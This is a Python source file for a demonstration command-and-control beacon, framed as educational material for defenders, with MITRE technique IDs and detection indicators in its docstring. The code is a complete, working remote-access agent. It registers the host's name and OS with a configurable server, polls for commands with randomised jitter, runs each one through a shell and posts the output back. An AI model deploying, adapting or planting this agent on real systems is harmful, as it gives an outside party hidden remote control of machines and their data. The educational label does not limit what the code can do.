"""
beacon.py — Demonstration C2 beacon agent.

FOR EDUCATIONAL USE ONLY — see LICENSE for responsible use guidelines.

Connects to a C2 server, polls for pending commands on a configurable
interval, executes them as shell commands, and returns the output.

This script exists to demonstrate the HTTP-polling beaconing pattern
used by real C2 frameworks (Cobalt Strike, Sliver, Havoc) so defenders
understand what host and network behaviour to look for.

MITRE ATT&CK techniques demonstrated:
  T1071.001  Application Layer Protocol: Web Protocols
  T1059.004  Command and Scripting Interpreter: Unix Shell
  T1105      Ingress Tool Transfer (concept demonstration)

Detection indicators this beacon generates:
  - Regular outbound HTTP GET to /api/beacon/<id>/poll
  - User-Agent: python-urllib3 (easily fingerprinted by proxy logs)
  - Process spawning via shell=True from a Python parent
  - Output POST to /api/beacon/<id>/result after each command
"""

from __future__ import annotations

import argparse
import json
import platform
import subprocess
import sys
import time
import urllib.error
import urllib.request

_DEFAULT_SERVER   = "http://127.0.0.1:5000"
_DEFAULT_INTERVAL = 10   # seconds between check-ins
_DEFAULT_JITTER   = 2    # ± seconds of random jitter added to interval
_MAX_OUTPUT_BYTES = 65_536

import random


# ─────────────────────────────────────────────────────────────────────────────
# HTTP client
# ─────────────────────────────────────────────────────────────────────────────

class _Http:
    """Minimal HTTP client — uses only stdlib urllib."""

    def __init__(self, server: str, token: str) -> None:
        self._server = server.rstrip("/")
        self._token  = token

    def post(self, path: str, payload: dict) -> dict:
        url  = f"{self._server}{path}"
        data = json.dumps(payload).encode()
        req  = urllib.request.Request(url, data=data, method="POST")
        req.add_header("Content-Type", "application/json")
        req.add_header("X-Beacon-Token", self._token)
        with urllib.request.urlopen(req, timeout=10) as resp:
            return json.loads(resp.read())

    def get(self, path: str) -> dict:
        url = f"{self._server}{path}"
        req = urllib.request.Request(url, method="GET")
        req.add_header("X-Beacon-Token", self._token)
        with urllib.request.urlopen(req, timeout=10) as resp:
            return json.loads(resp.read())


# ─────────────────────────────────────────────────────────────────────────────
# Beacon
# ─────────────────────────────────────────────────────────────────────────────

class Beacon:
    """HTTP-polling C2 beacon agent."""

    def __init__(self, server: str, token: str, interval: int, jitter: int) -> None:
        self._http     = _Http(server, token)
        self._interval = interval
        self._jitter   = jitter
        self._id: str  = ""

    # ── Lifecycle ─────────────────────────────────────────────────────────

    def register(self) -> bool:
        """Register with the C2 server and store the assigned beacon ID."""
        try:
            resp    = self._http.post("/api/beacon/register", {
                "hostname": platform.node(),
                "os":       platform.system(),
            })
            self._id = resp["id"]
            print(f"[*] Registered as beacon {self._id}")
            return True
        except Exception as exc:
            print(f"[!] Registration failed: {exc}", file=sys.stderr)
            return False

    def run(self) -> None:
        """Start the polling loop.  Runs until Ctrl+C or the server sends 'exit'."""
        if not self.register():
            sys.exit(1)

        print(
            f"[*] Polling every {self._interval}s (±{self._jitter}s jitter) "
            f"— Ctrl+C to stop"
        )
        try:
            while True:
                self._tick()
                sleep_secs = self._interval + random.randint(-self._jitter, self._jitter)
                time.sleep(max(1, sleep_secs))
        except KeyboardInterrupt:
            print("\n[*] Beacon stopped.")

    # ── One polling cycle ─────────────────────────────────────────────────

    def _tick(self) -> None:
        try:
            data = self._http.get(f"/api/beacon/{self._id}/poll")
        except Exception as exc:
            print(f"[!] Check-in failed: {exc}", file=sys.stderr)
            return

        command_id = data.get("command_id")
        command    = data.get("command")
        if not command:
            return

        print(f"[>] Task {command_id}: {command!r}")
        output, code = self._execute(command)
        print(f"[<] exit={code}  output={output[:60]!r}")

        try:
            self._http.post(f"/api/beacon/{self._id}/result", {
                "command_id": command_id,
                "command":    command,
                "output":     output[:_MAX_OUTPUT_BYTES],
                "exit_code":  code,
            })
        except Exception as exc:
            print(f"[!] Failed to send result: {exc}", file=sys.stderr)

    # ── Command execution ─────────────────────────────────────────────────

    def _execute(self, command: str) -> tuple[str, int]:
        """Execute a command and return (output, exit_code)."""
        # Built-in: sleep <n>
        parts = command.strip().split()
        if parts[0].lower() == "sleep" and len(parts) == 2:
            try:
                secs = int(parts[1])
                time.sleep(secs)
                return f"Slept {secs}s", 0
            except ValueError:
                return "Usage: sleep <seconds>", 1

        # Built-in: exit
        if command.strip().lower() == "exit":
            print("[*] Received exit command.")
            sys.exit(0)

        # Shell command
        try:
            proc = subprocess.run(
                command,
                shell=True,
                capture_output=True,
                text=True,
                timeout=60,
            )
            out = (proc.stdout + proc.stderr).strip()
            return out or "(no output)", proc.returncode
        except subprocess.TimeoutExpired:
            return "Timed out after 60s", 124
        except Exception as exc:
            return f"Execution error: {exc}", 1


# ─────────────────────────────────────────────────────────────────────────────
# CLI
# ─────────────────────────────────────────────────────────────────────────────

def main() -> None:
    p = argparse.ArgumentParser(
        description="Demonstration C2 beacon — FOR EDUCATIONAL USE ONLY"
    )
    p.add_argument("--server",   default=_DEFAULT_SERVER,
                   help=f"C2 server URL  (default: {_DEFAULT_SERVER})")
    p.add_argument("--token",    default="beaconkey",
                   help="Shared beacon token  (default: beaconkey)")
    p.add_argument("--interval", type=int, default=_DEFAULT_INTERVAL,
                   help=f"Check-in interval in seconds  (default: {_DEFAULT_INTERVAL})")
    p.add_argument("--jitter",   type=int, default=_DEFAULT_JITTER,
                   help=f"Random ± jitter in seconds  (default: {_DEFAULT_JITTER})")
    args = p.parse_args()

    Beacon(
        server  =args.server,
        token   =args.token,
        interval=args.interval,
        jitter  =args.jitter,
    ).run()


if __name__ == "__main__":
    main()
